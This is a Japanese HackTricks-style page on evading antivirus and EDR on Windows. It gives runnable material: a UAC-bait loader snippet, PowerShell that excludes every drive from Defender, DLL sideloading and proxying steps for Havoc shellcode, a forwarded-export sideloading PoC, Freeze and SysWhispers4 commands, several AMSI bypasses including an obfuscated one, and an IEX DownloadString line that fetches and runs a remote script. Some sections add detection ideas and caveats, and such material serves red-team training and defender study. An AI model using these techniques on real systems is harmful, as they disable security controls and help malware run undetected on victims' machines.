# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>ウイルス対策（AV）の回避

{{#include ../banners/hacktricks-training.md}}

**このページは最初に執筆したのは** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Defenderを停止する

- [defendnot](https://github.com/es3n1n/defendnot)：Windows Defenderを動作しないようにするツール。
- [no-defender](https://github.com/es3n1n/no-defender)：別のウイルス対策ソフトを装ってWindows Defenderを動作しないようにするツール。
- [管理者権限がある場合にDefenderを無効化](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Defenderを改変する前にインストーラーを装ってUACを誘導

ゲームチートを装う公開ローダーは、署名のないNode.js/Nexeインストーラーとして配布されることが多く、まず**ユーザーに昇格を求め**、その後にDefenderを無力化します。手順は単純です。

1. `net session`で管理者権限の有無を確認します。このコマンドは実行者が管理者権限を持つ場合にのみ成功するため、失敗すればローダーは標準ユーザーとして実行されています。
2. 直ちに`RunAs`動詞を指定して自身を再起動し、元のコマンドラインを維持したまま、想定どおりUACの同意プロンプトを表示させます。

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

被害者はすでに「クラック版」ソフトウェアをインストールしていると思い込んでいるため、通常はプロンプトを承認します。これにより、マルウェアはDefenderのポリシーを変更するのに必要な権限を得ます。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>すべてのドライブ文字に対する`MpPreference`の一括除外

昇格後、GachiLoaderのような攻撃チェーンは、サービスを直接無効化するのではなく、Defenderの死角を最大限に広げます。まずローダーはGUIのウォッチドッグを終了し（`taskkill /F /IM SecHealthUI.exe`）、続いて**極めて広範な除外**を追加して、すべてのユーザープロファイル、システムディレクトリ、リムーバブルディスクをスキャン対象外にします。

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

主な注目点：

- このループは、マウントされたすべてのファイルシステム（D:\, E:\, USBメモリなど）を対象にするため、**今後ディスク上のどこに配置されたペイロードも無視されます**。
- `.sys`拡張子の除外は将来を見据えたものです。攻撃者は、Defenderに再度手を加えることなく、後から署名のないドライバーを読み込める余地を残しています。
- すべての変更は`HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`以下に反映されるため、後続の段階で除外設定の存続を確認したり、UACを再度表示させずに対象を拡大したりできます。

Defenderのサービスは停止されないため、単純なヘルスチェックでは「ウイルス対策は有効」と報告され続けますが、実際にはリアルタイム検査がこれらのパスに一切及びません。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**ウイルス対策回避の手法**

現在、ウイルス対策ソフトは、ファイルが悪意あるものかどうかをさまざまな方法で判定します。静的検出、動的解析、そして高度なEDRでは振る舞い分析が用いられます。

### <span class="translation-source-anchor" id="static-detection"></span>**静的検出**

静的検出では、バイナリやスクリプトに含まれる既知の悪意ある文字列やバイト配列を検出するほか、ファイル自体から情報（ファイルの説明、会社名、デジタル署名、アイコン、チェックサムなど）を抽出します。そのため、既知の公開ツールを使うと、検出されやすくなる可能性があります。すでに解析され、悪意あるものとしてフラグが付けられていることが多いためです。この種の検出を回避する方法はいくつかあります。

- **暗号化**

バイナリを暗号化すれば、AVにプログラムを検出されなくなりますが、メモリ上で復号して実行するための何らかのローダーが必要になります。

- **難読化**

AVの検出を回避するには、バイナリやスクリプト内の文字列をいくつか変更するだけで済む場合もありますが、難読化する対象によっては時間のかかる作業になります。

- **独自ツールの開発**

独自のツールを開発すれば、既知の悪意あるシグネチャは存在しませんが、多くの時間と労力がかかります。

> [!TIP]
> Windows Defenderの静的検出に対するチェックには、[ThreatCheck](https://github.com/rasta-mouse/ThreatCheck)がおすすめです。これはファイルを複数のセグメントに分割し、Defenderに各セグメントを個別にスキャンさせます。これにより、バイナリ内で検出対象となった文字列やバイトを正確に特定できます。

実践的なAV回避についての[YouTubeプレイリスト](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf)もぜひご覧ください。

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>静的分類器向けのオフラインPE機能テスト

パックまたは暗号化されたペイロードのバイト列は、静的分類器への入力の一つにすぎません。EMBER2024は、インポート、エクスポート、セクション、ヘッダー、Authenticodeデータなど、PEの特徴量を抽出します。<sup>[[48]](#references)</sup>あるローダーの実験では、良性に見えるインポートを141個追加するとEMBER2024の悪意スコアが93%低下し、マルウェアに関連するインポートを追加するとスコアが上昇しました。これはそのモデルとサンプルにおける結果であり、特定のAV/EDR製品を確実に回避できることを示すものではありません。<sup>[[50]](#references)</sup>

許可されたローダーのテストでは、ペイロードと実行経路を一定に保ち、ビルドごとに意図した変数を一つだけ変更して、オフラインでスコアを比較します。ビルドの変更は複数の特徴量グループに影響することがあるため、生成されたPEの特徴量を調べてください。<sup>[[49]](#references)[[50]](#references)</sup>意図したインポートをIATに保持するには、選択したWin32 APIを到達可能なコードから呼び出します。選択内容を変え、ビルドごとに呼び出し箇所を分散させましょう。固定のカモフラージュ関数を作ると、シグネチャになる可能性があります。この実験では、有効なコード署名、エクスポートエントリ、`.pdata`を拡大する関数の追加によってもスコアが低下したと報告されています。無効な署名の影響はほとんどなく、`.pdata`の影響もわずかでした。<sup>[[50]](#references)</sup>

`thrember`パッケージは、特徴量の抽出とベンチマークモデルを提供します。インストール後、既存の`models`ディレクトリを指定して`thrember.download_models("models")`を実行し、その親ディレクトリからスコアラーを起動します。ダウンロード用ヘルパーは現在の作業ディレクトリを変更します。PE分類器は、スキャンサービスに送信せずに、ビルドを格納したディレクトリをスコアリングできます。<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

比較中はモデルと特徴抽出器のバージョンを固定してください。オフラインスコアが低くなったとしても、変更されたバイナリに対するこの分類器の反応を示すだけです。振る舞い分析やエミュレーション、ベンダーの異なるモデルを回避できることの証明にはなりません。<sup>[[49]](#references)[[50]](#references)</sup>仮想化ペイロードにおける[ビルドごとのポリモーフィズムと外側バイナリのカモフラージュ](virtualized-payload-execution.md#camouflaging-the-outer-go-executable)については、別の実行モデルを参照してください。

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**動的解析**

動的解析とは、AVがサンドボックス内でバイナリを実行し、悪意のある動作（例：ブラウザーのパスワードを復号して読み取ろうとする、LSASSのミニダンプを取得するなど）がないか監視することです。この部分は少し扱いが難しい場合がありますが、サンドボックスを回避するためにできることをいくつか紹介します。

- **実行前にスリープさせる** 実装方法によっては、AVの動的解析を回避するのに非常に有効な手段です。AVがファイルをスキャンできる時間は、ユーザーの作業を妨げないようごく短時間です。そのため、長時間スリープさせることでバイナリの解析を妨げられます。ただし、多くのAVサンドボックスでは、実装方法によってはスリープをスキップできるという問題があります。
- **マシンのリソースを確認する** 通常、サンドボックスで利用できるリソースはごくわずかです（例：2GB未満のRAM）。そうでなければ、ユーザーのマシンの動作が遅くなる可能性があります。CPUの温度やファンの回転速度を調べるなど、ここではさまざまな工夫もできます。サンドボックスですべてが実装されているとは限りません。
- **マシン固有のチェック** 「contoso.local」ドメインに参加しているユーザーのワークステーションを狙う場合、コンピューターのドメインを確認し、指定したものと一致するかどうかを調べられます。一致しなければ、プログラムを終了させることができます。

Microsoft Defenderのサンドボックス用コンピューター名はHAL9THです。そのため、マルウェアを実行する前にコンピューター名を確認し、HAL9THと一致すればDefenderのサンドボックス内にいると判断して、プログラムを終了させることができます。

<figure><img src="../images/image (209).png" alt=""><figcaption><p>出典：<a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

サンドボックス対策に関する、[@mgeeky](https://twitter.com/mariuszbit)によるその他の優れたヒント

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev チャンネル</p></figcaption></figure>

この記事で前述したように、**公開ツール**はいずれ**検出される**ようになります。そこで、自分にこう問いかけてみてください。

たとえば、LSASSをダンプしたい場合、**本当にmimikatzを使う必要があるでしょうか**？それとも、あまり知られていない別のプロジェクトでLSASSをダンプできるでしょうか。

おそらく後者が正解です。mimikatzを例にすると、AVやEDRに最も多く検出されるマルウェアの一つ、あるいは最も検出されるものと言ってもよいでしょう。プロジェクト自体は非常に優れていますが、AVを回避するために使うのは悪夢のように大変です。そのため、実現したいことに応じて代替手段を探しましょう。

> [!TIP]
> 回避のためにペイロードを変更する際は、Defenderの**サンプルの自動送信をオフにする**ようにしてください。また、長期的に回避を実現したいのであれば、**絶対にVirusTotalへアップロードしないでください**。特定のAVにペイロードが検出されるか確認したい場合は、VMにインストールし、サンプルの自動送信をオフにしてから、結果に納得できるまでそこでテストしてください。

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXEとDLL

可能な場合は常に、回避には**DLLの使用を優先してください**。私の経験では、DLLファイルは通常**検出されにくく**、解析される頻度も低いため、場合によっては検出を避けるための非常に簡単な方法です（もちろん、ペイロードをDLLとして実行する方法がある場合に限ります）。

この画像からわかるように、HavocのDLLペイロードはantiscan.meで26件中4件の検出率ですが、EXEペイロードは26件中7件です。

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>antiscan.meでの通常のHavoc EXEペイロードと通常のHavoc DLLペイロードの比較</p></figcaption></figure>

ここからは、DLLファイルを使ってさらにステルス性を高めるためのテクニックをいくつか紹介します。

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLLサイドローディングとプロキシ

**DLLサイドローディング**は、被害アプリケーションと悪意のあるペイロードを同じ場所に配置し、ローダーが使用するDLL検索順序を利用します。

[Siofra](https://github.com/Cybereason/siofra)と次のPowerShellスクリプトを使うと、DLLサイドローディングの影響を受けやすいプログラムを調べられます。

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

このコマンドは、「C:\Program Files\\」内にあるDLLハイジャックの影響を受けるプログラムと、それらが読み込もうとするDLLファイルの一覧を出力します。

**DLLハイジャック／サイドローディングが可能なプログラムを自分で探してみることを強くおすすめします**。この手法は適切に実行すればかなり隠密性が高いですが、公知のDLLサイドローディング可能なプログラムを使うと、簡単に発覚するおそれがあります。

プログラムが読み込もうとする名前の悪意あるDLLを配置するだけでは、ペイロードは読み込まれません。プログラムはそのDLL内に特定の関数があることを想定しているためです。この問題を解決するために、**DLLプロキシ／フォワーディング**と呼ばれる別の手法を使います。

**DLLプロキシ**は、プログラムがプロキシ（悪意ある）DLLに対して行う呼び出しを元のDLLに転送します。これにより、プログラムの機能を維持しながら、ペイロードの実行を制御できます。

[SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy)プロジェクトを[@flangvik](https://twitter.com/Flangvik/)から使用します。

以下が実行した手順です。

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

最後のコマンドによって、DLLのソースコードテンプレートと、名前を変更した元のDLLの2つのファイルが生成されます。

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

結果は以下のとおりです。

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

シェルコード（[SGN](https://github.com/EgeBalci/sgn)でエンコード）とプロキシDLLは、どちらも[antiscan.me](https://antiscan.me)での検出率が0/26でした!。成功と言えるでしょう。

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> DLLサイドローディングについて詳しく学ぶために、[S3cur3Th1sSh1tのTwitch配信アーカイブ](https://www.twitch.tv/videos/1644171543)と[ippsecの動画](https://www.youtube.com/watch?v=3eROsG_WNpE)もぜひご覧になることを**強くおすすめします**。

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>転送エクスポートの悪用（ForwardSideLoading）

WindowsのPEモジュールは、実際には「フォワーダー」である関数をエクスポートできます。コードを指す代わりに、エクスポートエントリには`TargetDll.TargetFunc`形式のASCII文字列が格納されています。呼び出し元がそのエクスポートを解決すると、Windowsローダーは次の処理を行います。

- `TargetDll`がまだ読み込まれていない場合は読み込む
- そこから`TargetFunc`を解決する

理解しておくべき重要な動作：
- `TargetDll`がKnownDLLの場合、保護されたKnownDLLs名前空間から提供されます（例：ntdll、kernelbase、ole32）。<sup>[[15]](#references)</sup>
- `TargetDll`がKnownDLLでない場合、通常のDLL検索順序が使われます。これには、転送先を解決するモジュールのディレクトリも含まれます。

これにより、間接的なサイドローディング手法が可能になります。KnownDLLではないモジュール名へ転送される関数をエクスポートする署名済みDLLを見つけ、そのDLLと同じ場所に、転送先モジュールと完全に同じ名前の攻撃者が制御するDLLを配置します。転送エクスポートが呼び出されると、ローダーは転送先を解決し、同じディレクトリからあなたのDLLを読み込んで、DllMainを実行します。<sup>[[13]](#references)</sup>

Windows 11で確認した例：

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll`はKnownDLLではないため、通常の検索順序で解決されます。

PoC（コピーして貼り付け）：
1) 署名済みのシステムDLLを、書き込み可能なフォルダーにコピーする
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) 同じフォルダーに悪意ある`NCRYPTPROV.dll`を配置します。コードを実行させるには最小限のDllMainで十分です。DllMainを呼び出させるために、転送される関数を実装する必要はありません。
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) 署名済みLOLBinでフォワードを実行する:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

観測された動作:
- rundll32（署名済み）がサイドバイサイドの`keyiso.dll`（署名済み）を読み込む
- `KeyIsoSetAuditingInterface`を解決する際、ローダーはフォワードをたどって`NCRYPTPROV.SetAuditingInterface`に進む
- 続いてローダーは`C:\test`から`NCRYPTPROV.dll`を読み込み、その`DllMain`を実行する
- `SetAuditingInterface`が実装されていない場合、「APIが見つからない」というエラーが表示されるのは、すでに`DllMain`が実行された後です

調査のヒント：
- 転送先モジュールがKnownDLLではないフォワードエクスポートに注目します。KnownDLLの一覧は`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`にあります。
- 次のようなツールを使って、フォワードエクスポートを列挙できます:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- 候補を検索するには、Windows 11のフォワーダーインベントリを参照してください: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

検出／防御のアイデア:
- LOLBin（例: rundll32.exe）がシステム以外のパスから署名済みDLLを読み込み、その後、そのディレクトリから同じベース名を持つ非KnownDLLを読み込む動作を監視する
- 次のようなプロセス／モジュールの連鎖を検知する: `rundll32.exe` → システム以外の`keyiso.dll` → ユーザーが書き込み可能なパスにある`NCRYPTPROV.dll`
- コード整合性ポリシー（WDAC/AppLocker）を適用し、アプリケーションディレクトリでの書き込みと実行を禁止する

## <span class="translation-source-anchor" id="freeze"></span>[**凍結**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Freezeを使うと、ステルス性を保ちながらシェルコードを読み込み、実行できます。

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> 回避はいたちごっこです。今日有効な手法も明日には検出される可能性があるため、決して1つのツールだけに頼らず、可能であれば複数の回避手法を組み合わせてみてください。

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>直接／間接システムコールとSSN解決（SysWhispers4）

EDRはしばしば、`ntdll.dll`のシステムコールスタブに**ユーザーモードのインラインフック**を設置します。これらのフックを回避するには、正しい**SSN**（System Service Number）を読み込み、フックされたエクスポートのエントリポイントを実行せずにカーネルモードへ移行する**直接**または**間接**システムコールスタブを生成できます。<sup>[[32]](#references)</sup>

**呼び出し方法:**
- **直接（埋め込み）**: 生成されたスタブ内に`syscall`/`sysenter`/`SVC #0`命令を出力します（`ntdll`のエクスポートは呼び出しません）。
- **間接**: `ntdll`内にある既存の`syscall`ガジェットへジャンプし、カーネルへの移行が`ntdll`から発生したように見せます（ヒューリスティック検出の回避に有効）。**ランダム化間接方式**では、呼び出しごとにプールからガジェットを選択します。
- **エッグハント**: 静的な`0F 05`オペコード列をディスク上に埋め込まず、実行時にシステムコール列を解決します。

**フック耐性のあるSSN解決方法:**
- **FreshyCalls（VAソート）**: スタブのバイト列を読み取る代わりに、システムコールスタブを仮想アドレス順にソートしてSSNを推定します。
- **SyscallsFromDisk**: クリーンな`\KnownDlls\ntdll.dll`をマップし、その`.text`からSSNを読み取ってからマップを解除します（メモリ内のすべてのフックを回避）。
- **RecycledGate**: VA順のSSN推定と、スタブがクリーンな場合のオペコード検証を組み合わせ、フックされている場合はVA推定にフォールバックします。
- **ハードウェアブレークポイント**: `syscall`命令にDR0を設定し、VEHを使って実行時に`EAX`からSSNを取得します。フックされたバイト列の解析は不要です。

SysWhispers4の使用例:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

SSNを取得するためにクリーンなx64の`ntdll`システムコールエクスポートを解析する場合は、`4C 8B D1 B8`（`mov r10, rcx; mov eax, imm32`）と、`F3 0F 1E FA`（`endbr64`）が前置された同じシーケンスの両方を許容します。後者はCETプレフィックス付きのスタブです。SSNが常に固定オフセットにあると仮定するパーサーでは、これを見落とします。間接システムコールの初期化に失敗し、ローダーが`GetProcAddress`にフォールバックすると、これらのエクスポート経由の呼び出しで再びユーザーモードのフックに遭遇する可能性があります。<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>`tprtdll.dll`内の代替システムコールエクスポート

このプロジェクトによると、`tprtdll.dll`はMicrosoftの署名が付いたDLLで、Windows 11ビルド26100以降では`C:\Windows\System32\`に存在します。`ntdll.dll`とは異なるコードアドレスを持つため、`ntdll`のシステムコールエントリポイントだけをパッチするフックでは、対応する`tprtdll`のスタブはパッチされません。上記のSSN解決方法とは異なり、この方法では`tprtdll.dll`をロードし、利用可能な`Nt*`または`Zw*`エクスポートを`GetProcAddress`経由で直接呼び出します。DLLと必要なエクスポートが存在することを確認し、適切なNT関数プロトタイプを使用してください。<sup>[[55]](#references)</sup>

自己インジェクションのPoCでは、`tprtdll!NtAllocateVirtualMemoryEx`を使ってRWメモリを割り当て、`memcpy`でバイト列をコピーし、`tprtdll!ZwProtectVirtualMemory`で領域をRXに変更し、`tprtdll!RtlCreateUserThread`でスレッドを開始します。<sup>[[56]](#references)</sup>クロスプロセス版では、アクセス可能な対象プロセスハンドルが必要で、コピーには`WriteProcessMemory`を使用します。<sup>[[57]](#references)</sup> プロジェクトのエクスポート一覧には`NtOpenProcess`、`NtWriteVirtualMemory`、`NtCreateThreadEx`がないため、すべてのインジェクション操作で代替エクスポートを使えるわけではありません。<sup>[[55]](#references)</sup>

このPoCからは、`RtlCreateUserThread`が直接システムコールを行うスタブであることや、エクスポートを`tprtdll`から解決しただけで、その内部呼び出しが`ntdll`のフックを回避できることは確認できません。<sup>[[56]](#references)</sup> クロスプロセスの例では、インジェクター内で解決した`WinExec`と`ExitThread`のアドレスも埋め込まれています。例のペイロードを機能させるには、これらのアドレスが対象プロセス内でも有効でなければなりません。<sup>[[57]](#references)</sup>

これは対応する`ntdll`エクスポートに限定されたフックだけを回避するものであり、カーネルレベルの監視からシステムコールを隠すものではありません。<sup>[[55]](#references)</sup>リモート書き込みや新しいスレッドを使わないインジェクション経路については、[スレッド名呼び出しと待機中スレッドの乗っ取り](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)を参照してください。

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI（マルウェア対策スキャンインターフェイス）

AMSIは「[ファイルレスマルウェア](https://en.wikipedia.org/wiki/Fileless_malware)」を防ぐために作られました。当初、AVがスキャンできるのは**ディスク上のファイル**だけでした。そのため、ペイロードを**メモリ内で直接**実行できれば、AVには十分な可視性がなく、それを阻止できませんでした。

AMSI機能は、Windowsの以下のコンポーネントに統合されています。

- ユーザー アカウント制御（UAC）（EXE、COM、MSI の昇格、または ActiveX のインストール）
- PowerShell（スクリプト、対話的な使用、動的なコード評価）
- Windows Script Host（wscript.exe と cscript.exe）
- JavaScript と VBScript
- Office VBA マクロ

スクリプトの内容を暗号化も難読化もされていない形式で公開することで、ウイルス対策ソリューションがスクリプトの動作を検査できるようにします。

`IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')`を実行すると、Windows Defender で次の警告が表示されます。

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

`amsi:`に続けて、スクリプトの実行元となった実行可能ファイルのパスが付加されていることに注目してください。この場合は powershell.exe です

ディスクにはファイルを一切書き込みませんでしたが、AMSI によってメモリ内で検知されました。

さらに、**.NET 4.8**以降では、C# コードも AMSI を通じて実行されます。これには、メモリ内で実行するための`Assembly.Load(byte[])`も影響を受けます。そのため、AMSI を回避してメモリ内で実行したい場合は、古いバージョンの .NET（4.7.2 以下など）を使用することが推奨されます。

AMSI を回避する方法はいくつかあります。

- **難読化**

AMSI は主に静的検知を行うため、読み込もうとするスクリプトを変更することは、検知を回避する有効な方法になり得ます。

ただし、AMSI には複数の層があってもスクリプトの難読化を解除する機能があるため、やり方によっては難読化が逆効果になる可能性があります。そのため、回避はそれほど単純ではありません。ただ、場合によっては変数名をいくつか変更するだけで済むこともあるので、どの程度検知対象になっているかによります。

- **AMSI のバイパス**

AMSI は DLL を PowerShell（および cscript.exe、wscript.exe など）のプロセスに読み込むことで実装されているため、権限のないユーザーとして実行している場合でも簡単に改ざんできます。この AMSI の実装上の欠陥を利用して、研究者たちは AMSI スキャンを回避する複数の方法を見つけています。

**エラーを強制的に発生させる**

AMSI の初期化を失敗させる（amsiInitFailed）と、現在のプロセスではスキャンが開始されなくなります。これは当初[Matt Graeber](https://twitter.com/mattifestation)によって公開され、Microsoft は広く利用されるのを防ぐためのシグネチャを開発しました。

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

PowerShell のコードを1行実行するだけで、現在の PowerShell プロセスでは AMSI を使用不能にできました。もちろん、この行は AMSI 自体によって検知されているため、この手法を使うには何らかの変更が必要です。

こちらは[GitHub Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db)から引用した、改変版の AMSI バイパスです。

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

この記事が公開されると、おそらく検知対象になることに留意してください。検知を避けるつもりなら、コードを公開しないでください。

**メモリのパッチ適用**

この手法は当初[@RastaMouse](https://twitter.com/_RastaMouse/)によって発見され、amsi.dll 内にある「AmsiScanBuffer」関数（ユーザーが提供した入力をスキャンする関数）のアドレスを特定し その関数を E_INVALIDARG のコードを返す命令で上書きします。こうすると、実際のスキャン結果は 0 となり、クリーンな結果として解釈されます。

> [!TIP]
> 詳しい説明については[https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/)をお読みください。

PowerShellでAMSIを回避する手法はほかにも数多くあります。詳しくは[**こちらのページ**](basic-powershell-for-pentesters/index.html#amsi-bypass)と[**こちらのリポジトリ**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell)をご覧ください。

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>不一致なASTノードを介したPowerShell ScriptBlockのすり替え

PowerShellの`ScriptBlockAst`では、ある解析済みブロックの**ソース範囲**と、別のブロックの**実行可能な`EndBlock`** を組み合わせられます。<sup>[[58]](#references)[[59]](#references)</sup>AMSIとScript Block Loggingには、無害な範囲が渡される一方で、PowerShellは置き換えられたステートメントをコンパイルします。<sup>[[58]](#references)</sup>上記の`amsi.dll`パッチとは異なり、これはAMSIを変更しません。<sup>[[58]](#references)</sup>この不一致が適用されるのは細工されたスクリプトブロックであり、プロセス内の後続のスクリプトには 適用されません。<sup>[[58]](#references)</sup>

次の無害な例では、この不一致を作り出して結果を実行します。範囲には`Hello`と記されていますが、コピーされたendブロックは代わりに`World`を実行します。<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

公開されているPowerShellスニペットは`$sb`を作成しますが、これを**実行しません**。この単独の例で不一致を示すには`& $sb`が必要です。使われていない`System.Net.WebClient`の初期化は、ASTの仕組みとは無関係です。<sup>[[59]](#references)[[60]](#references)</sup>Script Block Loggingには誤解を招くテキストが記録されることがありますが、モジュールのログには、実行されたコマンドが記録される可能性があります。<sup>[[58]](#references)[[60]](#references)</sup>これは完全なログ回避ではありません。別個の[PowerShellモジュールとコマンドレット解決の例](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions)には、異なる前提条件があります。

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>`AmsiScanBuffer`のパッチ適用ではなく、AMSI COMのスキャンポインターをリダイレクトする

別のプロセス内回避手法では、`AmsiScanBuffer`のエントリポイントには手を加えません。報告されている64ビット.NETローダーでは、CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`からAMSI COMオブジェクトを作成し、`Marshal.GetIUnknownForObject()`でインターフェースポインターを取得します。さらに、オフセット`0x18`にあるそのvtableスロットをスキャン呼び出しのターゲットとして使用します。このローダーは、`Console.Clear()`のネイティブポインターに小さなx64スタブを適用し、`VirtualProtect()`を使ってそのvtableエントリーをスタブに変更した後、ページの保護属性を元に戻します。これは64ビットのポインター幅と想定されるCOMレイアウトの両方を前提としています。任意のAMSIインターフェースやビルドに適用できる汎用オフセットではありません。それ以前に確認された段階は[署名済みAppDomainManagerサイドカーの読み込み](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget)と [RESXのデシリアライズ](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml)です。<sup>[[51]](#references)</sup>

